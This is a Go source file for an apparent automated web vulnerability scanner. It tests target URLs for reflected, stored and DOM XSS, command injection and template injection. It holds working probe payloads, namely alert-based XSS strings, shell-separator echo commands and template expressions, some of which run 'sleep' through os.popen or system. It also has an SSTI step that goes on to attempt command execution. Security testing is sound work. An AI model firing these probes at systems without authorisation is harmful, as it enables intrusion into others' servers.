package main

import (
	"context"
	"fmt"
	"regexp"
	"strings"
	"time"
)

// --- reflection helpers -----------------------------------------------------

func detectReflectionContext(body, marker string) (string, int) {
	idx := strings.Index(body, marker)
	if idx < 0 {
		return "", -1
	}
	prefix := body[:idx]
	if len(prefix) > 600 {
		prefix = prefix[len(prefix)-600:]
	}
	low := strings.ToLower(prefix)
	lastOpenScript := strings.LastIndex(low, "<script")
	lastCloseScript := strings.LastIndex(low, "</script")
	if lastOpenScript > lastCloseScript {
		return "script", idx
	}
	if strings.LastIndex(low, "<!--") > strings.LastIndex(low, "-->") {
		return "comment", idx
	}
	lastTag := strings.LastIndex(low, "<")
	lastGt := strings.LastIndex(low, ">")
	if lastTag > lastGt {
		// Inside a tag; infer quote state from text after last '<'.
		tag := low[lastTag:]
		if c := strings.Count(tag, `"`); c%2 == 1 {
			return "attr_double", idx
		}
		if c := strings.Count(tag, `'`); c%2 == 1 {
			return "attr_single", idx
		}
		return "attr_unquoted", idx
	}
	return "html", idx
}

func payloadLooksExecutable(body, payload string) bool {
	if payload == "" {
		return false
	}
	if !strings.Contains(body, payload) {
		return false
	}
	lowPayload := strings.ToLower(payload)
	lowBody := strings.ToLower(body)
	if strings.Contains(lowBody, strings.ToLower(payload)) {
		for _, trig := range xssTriggers {
			if strings.Contains(lowPayload, strings.ToLower(trig)) {
				return true
			}
		}
		if strings.Contains(lowPayload, "<script") || strings.Contains(lowPayload, "javascript:") {
			return true
		}
		if strings.Contains(lowPayload, "<svg") || strings.Contains(lowPayload, "<img") ||
			strings.Contains(lowPayload, "<iframe") || strings.Contains(lowPayload, "<body") {
			return true
		}
	}
	return false
}

func xssPayloadsForContext(ctxName string) []string {
	switch ctxName {
	case "html":
		out := append([]string{}, xssHTMLPayloads...)
		out = append(out, xssPolyglots...)
		out = append(out, seedRaws("xss", "html", "html")...)
		return dedupeStrings(out)
	case "attr", "attr_double", "attr_single", "attr_unquoted":
		out := append([]string{}, xssAttrPayloads...)
		out = append(out, xssPolyglots...)
		out = append(out, seedRaws("xss", "attr", "attr")...)
		return dedupeStrings(out)
	case "script", "js":
		out := append([]string{}, xssJSPayloads...)
		out = append(out, xssPolyglots...)
		out = append(out, seedRaws("xss", "js", "js")...)
		return dedupeStrings(out)
	case "comment":
		out := append([]string{}, xssCommentPayloads...)
		out = append(out, seedRaws("xss", "comment", "comment")...)
		return dedupeStrings(out)
	default:
		out := append([]string{}, xssPolyglots...)
		out = append(out, xssHTMLPayloads...)
		out = append(out, xssAttrPayloads...)
		out = append(out, xssJSPayloads...)
		out = append(out, xssCommentPayloads...)
		out = append(out, seedRaws("xss", "", "html", "attr", "js", "comment", "angular", "json")...)
		return dedupeStrings(out)
	}
}

func xssScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	reqCtx := strings.ToLower(strings.TrimSpace(args.str("context", "all")))
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}

	res := newResult("xsscheck", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["confirmed"] = false
	res["context"] = ""
	res["reflected"] = false

	marker := "aimyxss" + randomID(10)
	mr := sendProbe(ctx, s, rawURL, param, marker, post, data)
	detectedCtx := "html"
	if respOK(mr) {
		if c, idx := detectReflectionContext(mr.Text, marker); idx >= 0 {
			res["reflected"] = true
			detectedCtx = c
			res["context"] = c
			addEvidence(res, "反射上下文: "+c, 0.15)
		} else if reflected(mr.Text, marker) {
			res["reflected"] = true
			addEvidence(res, "参数被 HTML 转义后反射", 0.15)
		}
	}
	ctxForPayloads := reqCtx
	if ctxForPayloads == "" {
		ctxForPayloads = "all"
	}
	if ctxForPayloads == "all" {
		res["detected_context"] = detectedCtx
	}

	escapedOnly := ""
	payloads := xssPayloadsForContext(ctxForPayloads)
	if len(payloads) > 70 {
		payloads = payloads[:70]
	}
	for _, payload := range payloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		if payloadLooksExecutable(r.Text, payload) {
			res["vulnerable"] = true
			res["confirmed"] = true
			res["type"] = "reflected_" + ctxForPayloads
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "xss", Severity: "high", Title: "反射型 XSS (" + ctxForPayloads + ")",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        fmt.Sprintf("载荷未转义反射于 %s 上下文", ctxForPayloads),
				ConfidenceScore: 0.85,
				Details:         map[string]any{"context": ctxForPayloads},
			})
			break
		}
		if escapedOnly == "" && reflected(r.Text, payload) {
			escapedOnly = payload
		}
	}
	if v, _ := res["vulnerable"].(bool); !v && escapedOnly != "" {
		addEvidence(res, "载荷被转义/编码后反射（未确认执行）: "+escapedOnly, 0.25)
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func xssScanRun(ctx context.Context, args callArgs) (any, error) { return xssScan(ctx, args) }

func xssValidateRun(ctx context.Context, args callArgs) (any, error) {
	res, err := xssScan(ctx, args)
	if err != nil {
		return nil, err
	}
	v, _ := res["vulnerable"].(bool)
	c, _ := res["confirmed"].(bool)
	res["tool"] = "xss-validate"
	res["validated"] = v && c
	res["validated_context"] = res["context"]
	return finishResult(res), nil
}

func xssVerifyRun(ctx context.Context, args callArgs) (any, error) {
	res, err := xssScan(ctx, args)
	if err != nil {
		return nil, err
	}
	v, _ := res["vulnerable"].(bool)
	c, _ := res["confirmed"].(bool)
	res["tool"] = "xss-verify"
	res["browser_available"] = false
	res["verified"] = v && c
	res["method"] = "http_reflection"
	if v && c {
		addEvidence(res, "服务端反射验证通过（无内置浏览器，未做 JS 执行）", 0.85)
	}
	return finishResult(res), nil
}

func xssStoreRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "comment")
	storeURL := args.str("store_url", "")
	if storeURL == "" {
		storeURL = rawURL
	}
	fetchURL := args.str("fetch_url", "")
	if fetchURL == "" {
		fetchURL = rawURL
	}
	asJSON := args.boolv("json_body")
	data := postDataMap(args)
	base := s.get(ctx, fetchURL, nil)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("xss-store", rawURL)
	res["url"] = rawURL
	res["store_url"] = storeURL
	res["fetch_url"] = fetchURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["stored"] = false
	res["confirmed"] = false

	payloads := []string{
		`<script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`"><svg onload=alert(1)>`,
		`<details open ontoggle=alert(1)>`,
		`<script>alert(document.domain)</script>`,
	}
	for _, payload := range payloads {
		var writeRes *httpResult
		if asJSON {
			body := map[string]any{param: payload}
			for k, v := range data {
				body[k] = v
			}
			writeRes = s.postJSON(ctx, storeURL, body, nil)
		} else {
			form := formFromData(data)
			if form == nil {
				form = map[string]string{}
			}
			form[param] = payload
			writeRes = s.postForm(ctx, storeURL, form, nil)
		}
		if !respOK(writeRes) {
			continue
		}
		fr := s.get(ctx, fetchURL, nil)
		if !respOK(fr) {
			continue
		}
		if payloadLooksExecutable(fr.Text, payload) {
			res["vulnerable"] = true
			res["confirmed"] = true
			res["stored"] = true
			res["type"] = "stored_xss"
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "stored_xss", Severity: "high", Title: "存储型 XSS",
				URL: fetchURL, Param: param, Payload: payload,
				Evidence:        "写入后二次渲染包含未转义载荷",
				ConfidenceScore: 0.88,
			})
			break
		}
		if reflected(fr.Text, payload) && strings.Contains(fr.Text, "&lt;") {
			addEvidence(res, "载荷已存储但被转义: "+payload, 0.35)
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- DOM XSS ----------------------------------------------------------------

var (
	reScriptBlock = regexp.MustCompile(`(?is)<script\b[^>]*>(.*?)</script>`)
	domSources    = []string{"location.search", "location.hash", "location.href", "document.url", "document.uri", "document.referrer", "window.name", "document.cookie", "urlsearchparams", "decodeuricomponent"}
	domSinks      = []string{"innerhtml", "outerhtml", "document.write", "document.writeln", "insertadjacenthtml", "eval(", "settimeout(", "setinterval(", "new function(", "srcdoc", "element.src", "location.href =", "location.replace("}
)

func domXssRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	r := s.get(ctx, rawURL, nil)
	if err := requireReachable(r); err != nil {
		return nil, err
	}
	res := newResult("dom-xss", rawURL)
	res["url"] = rawURL
	res["scripts_analyzed"] = 0
	res["sources"] = []string{}
	res["sinks"] = []string{}
	res["findings_detail"] = []map[string]any{}
	allSources := map[string]bool{}
	allSinks := map[string]bool{}
	scripts := reScriptBlock.FindAllStringSubmatch(r.Text, -1)
	res["scripts_analyzed"] = len(scripts)
	for i, sc := range scripts {
		code := sc[1]
		low := strings.ToLower(code)
		var foundSources, foundSinks []string
		for _, src := range domSources {
			if strings.Contains(low, src) {
				foundSources = append(foundSources, src)
				allSources[src] = true
			}
		}
		for _, sink := range domSinks {
			if sink == "" {
				continue
			}
			if strings.Contains(low, sink) {
				foundSinks = append(foundSinks, sink)
				allSinks[sink] = true
			}
		}
		// Also detect inline event handler source access.
		if strings.Contains(low, "location") && strings.Contains(low, "innerhtml") &&
			!containsString(foundSources, "location.search") && !containsString(foundSources, "location.hash") {
			foundSources = append(foundSources, "location")
			allSources["location"] = true
		}
		if len(foundSources) > 0 && len(foundSinks) > 0 {
			snippet := sanitizePreview(code, 240)
			detail := map[string]any{
				"script_index": i, "sources": foundSources, "sinks": foundSinks,
				"snippet": snippet,
			}
			details, _ := res["findings_detail"].([]map[string]any)
			res["findings_detail"] = append(details, detail)
			addFinding(res, findingSpec{
				Type: "dom_xss", Severity: "medium", Title: "DOM XSS 静态配对",
				URL: rawURL, Evidence: fmt.Sprintf("source=%v sink=%v snippet=%s", foundSources, foundSinks, snippet),
				ConfidenceScore: 0.55, Details: detail,
			})
		}
	}
	res["sources"] = mapKeys(allSources)
	res["sinks"] = mapKeys(allSinks)
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func containsString(list []string, s string) bool {
	for _, x := range list {
		if x == s {
			return true
		}
	}
	return false
}

// --- command injection ------------------------------------------------------

func cmdiScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "cmd")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("cmdi", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""

	patterns := cachedCompiled("cmdi_indicators", func() []namedRegex { return compiledNamed(cmdiIndicators) })
	_, baseHit := matchNamed(patterns, base.Text)

	// Output-based: fixed product marker computed by the shell.
	const fa, fb = 137, 293
	product := fmt.Sprintf("%d", fa*fb)
	baseHasProduct := strings.Contains(base.Text, product)
	payloads := []string{
		fmt.Sprintf(";echo $((%d*%d))", fa, fb),
		fmt.Sprintf("|echo $((%d*%d))", fa, fb),
		fmt.Sprintf("&&echo $((%d*%d))", fa, fb),
		fmt.Sprintf("$(echo $((%d*%d)))", fa, fb),
	}
	payloads = append(payloads, cmdiOutputPayloads...)
	payloads = append(payloads, seedRaws("cmdi", "", "output")...)
	payloads = dedupeStrings(payloads)
	if len(payloads) > 35 {
		payloads = payloads[:35]
	}
	for _, payload := range payloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		if !baseHasProduct && strings.Contains(r.Text, product) && strings.Contains(payload, "$((") {
			res["vulnerable"] = true
			res["type"] = "output"
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "cmdi", Severity: "critical", Title: "命令注入（回显）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        "命令计算结果回显: " + product,
				ConfidenceScore: 0.9,
			})
			break
		}
		if label, ok := matchNamed(patterns, r.Text); ok && !baseHit {
			res["vulnerable"] = true
			res["type"] = "output"
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "cmdi", Severity: "critical", Title: "命令注入（回显）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        "命令输出特征: " + label + "; " + respPreview(r, 100),
				ConfidenceScore: 0.85,
			})
			break
		}
	}

	// Time-based.
	if v, _ := res["vulnerable"].(bool); !v {
		baseDur := durationOf(base)
		timePayloads := append([]string{}, cmdiTimePayloads...)
		timePayloads = append(timePayloads, seedRaws("cmdi", "", "time", "blind_oob")...)
		timePayloads = dedupeStrings(timePayloads)
		if len(timePayloads) > 12 {
			timePayloads = timePayloads[:12]
		}
		for _, payload := range timePayloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			if !respOK(r) {
				continue
			}
			elapsed := durationOf(r)
			if elapsed >= baseDur+1600*time.Millisecond && elapsed >= 1800*time.Millisecond {
				res["vulnerable"] = true
				res["type"] = "time"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "cmdi_time", Severity: "high", Title: "命令注入（时间盲注）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("延迟 %.2fs（基线 %.2fs）", elapsed.Seconds(), baseDur.Seconds()),
					ConfidenceScore: 0.75,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); v {
		res["confirmed"] = true
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func cmdiScanRun(ctx context.Context, args callArgs) (any, error) { return cmdiScan(ctx, args) }

// --- SSTI -------------------------------------------------------------------

func sstiTemplates(a, b int) []struct {
	Payload string
	Engine  string
} {
	return []struct {
		Payload string
		Engine  string
	}{
		{fmt.Sprintf("{{%d*%d}}", a, b), "jinja2/twig/handlebars"},
		{fmt.Sprintf("${{%d*%d}}", a, b), "jinja2"},
		{fmt.Sprintf("${%d*%d}", a, b), "freemarker/velocity/mako"},
		{fmt.Sprintf("<%%= %d*%d %%>", a, b), "erb/ejs"},
		{fmt.Sprintf("#{%d*%d}", a, b), "ruby"},
		{fmt.Sprintf("{%d*%d}", a, b), "smarty"},
		{fmt.Sprintf("@(%d*%d)", a, b), "razor"},
		{fmt.Sprintf("{{%d*'%d'}}", a, b), "jinja2"},
		{fmt.Sprintf("{{%d*%d}}", a, b), "generic"},
		{fmt.Sprintf("${%d*'%d'}", a, b), "twig"},
		{fmt.Sprintf("{{= %d*%d }}", a, b), "doT"},
	}
}

func sstiScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "name")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("ssti", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["engine"] = ""

	a, b := 137, 293
	product := fmt.Sprintf("%d", a*b)
	baseHasProduct := strings.Contains(base.Text, product)
	enginePatterns := map[string][]string{}
	for eng, pats := range sstiEnginePatterns {
		enginePatterns[eng] = pats
	}
	for _, tpl := range sstiTemplates(a, b) {
		r := sendProbe(ctx, s, rawURL, param, tpl.Payload, post, data)
		if !respOK(r) {
			continue
		}
		if !baseHasProduct && strings.Contains(r.Text, product) {
			res["vulnerable"] = true
			res["type"] = "ssti"
			res["payload"] = tpl.Payload
			res["engine"] = tpl.Engine
			addFinding(res, findingSpec{
				Type: "ssti", Severity: "critical", Title: "服务端模板注入 (SSTI)",
				URL: rawURL, Param: param, Payload: tpl.Payload,
				Evidence:        fmt.Sprintf("模板算式求值回显 %s (=%d*%d)", product, a, b),
				ConfidenceScore: 0.88,
				Details:         map[string]any{"engine": tpl.Engine},
			})
			break
		}
		for eng, pats := range enginePatterns {
			for _, pat := range pats {
				if re, err := regexp.Compile("(?is)" + pat); err == nil && re.MatchString(r.Text) && !re.MatchString(base.Text) {
					res["vulnerable"] = true
					res["type"] = "ssti_error"
					res["payload"] = tpl.Payload
					res["engine"] = eng
					addFinding(res, findingSpec{
						Type: "ssti", Severity: "high", Title: "服务端模板注入（引擎指纹）",
						URL: rawURL, Param: param, Payload: tpl.Payload,
						Evidence:        "响应出现模板引擎指纹: " + eng,
						ConfidenceScore: 0.65,
					})
				}
			}
		}
		if v, _ := res["vulnerable"].(bool); v {
			break
		}
	}

	// Time-based fallback.
	if v, _ := res["vulnerable"].(bool); !v {
		baseDur := durationOf(base)
		timePayloads := []string{
			`{{ cycler.__init__.__globals__.os.popen('sleep 2').read() }}`,
			`{{ self.__init__.__globals__.__builtins__.__import__('time').sleep(2) }}`,
			`<%= system('sleep 2') %>`,
			`${T(java.lang.Thread).sleep(2000)}`,
		}
		for _, payload := range timePayloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			if !respOK(r) {
				continue
			}
			elapsed := durationOf(r)
			if elapsed >= baseDur+1500*time.Millisecond && elapsed >= 1700*time.Millisecond {
				res["vulnerable"] = true
				res["type"] = "ssti_time"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "ssti_time", Severity: "high", Title: "SSTI（时间盲注）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("延迟 %.2fs（基线 %.2fs）", elapsed.Seconds(), baseDur.Seconds()),
					ConfidenceScore: 0.7,
				})
				break
			}
		}
	}

	// RCE follow-up.
	if v, _ := res["vulnerable"].(bool); v {
		for _, payload := range sstiRCEPayloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			if !respOK(r) {
				continue
			}
			if ev := findCmdEvidence(r.Text); ev != "" {
				res["rce"] = true
				res["rce_payload"] = payload
				addFinding(res, findingSpec{
					Type: "ssti_rce", Severity: "critical", Title: "SSTI 命令执行",
					URL: rawURL, Param: param, Payload: payload, Evidence: ev,
					ConfidenceScore: 0.85,
				})
				break
			}
		}
		res["confirmed"] = true
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func findCmdEvidence(body string) string {
	patterns := cachedCompiled("cmdi_indicators", func() []namedRegex { return compiledNamed(cmdiIndicators) })
	if label, ok := matchNamed(patterns, body); ok {
		return "命令执行输出特征: " + label
	}
	return ""
}

func sstiScanRun(ctx context.Context, args callArgs) (any, error) { return sstiScan(ctx, args) }

func sstiStoreRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "name")
	storeURL := args.str("store_url", "")
	if storeURL == "" {
		storeURL = rawURL
	}
	fetchURL := args.str("fetch_url", "")
	if fetchURL == "" {
		fetchURL = rawURL
	}
	asJSON := args.boolv("json_body")
	data := postDataMap(args)
	base := s.get(ctx, fetchURL, nil)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("ssti-store", rawURL)
	res["url"] = rawURL
	res["store_url"] = storeURL
	res["fetch_url"] = fetchURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["stored"] = false

	a, b := 173, 251
	product := fmt.Sprintf("%d", a*b)
	baseHasProduct := strings.Contains(base.Text, product)
	payloads := []string{
		fmt.Sprintf("{{%d*%d}}", a, b),
		fmt.Sprintf("${%d*%d}", a, b),
		fmt.Sprintf("<%%= %d*%d %%>", a, b),
		fmt.Sprintf("{%d*%d}", a, b),
		fmt.Sprintf("#{%d*%d}", a, b),
	}
	for _, payload := range payloads {
		var writeRes *httpResult
		if asJSON {
			body := map[string]any{param: payload}
			for k, v := range data {
				body[k] = v
			}
			writeRes = s.postJSON(ctx, storeURL, body, nil)
		} else {
			form := formFromData(data)
			if form == nil {
				form = map[string]string{}
			}
			form[param] = payload
			writeRes = s.postForm(ctx, storeURL, form, nil)
		}
		if !respOK(writeRes) {
			// Store endpoint might be a JSON API even without json_body flag.
			if data != nil {
				continue
			}
		}
		fr := s.get(ctx, fetchURL, nil)
		if !respOK(fr) {
			continue
		}
		if !baseHasProduct && strings.Contains(fr.Text, product) {
			res["vulnerable"] = true
			res["confirmed"] = true
			res["stored"] = true
			res["type"] = "stored_ssti"
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "stored_ssti", Severity: "critical", Title: "存储型模板注入 (SSTI)",
				URL: fetchURL, Param: param, Payload: payload,
				Evidence:        fmt.Sprintf("写入后二次渲染求值回显 %s", product),
				ConfidenceScore: 0.88,
			})
			break
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}
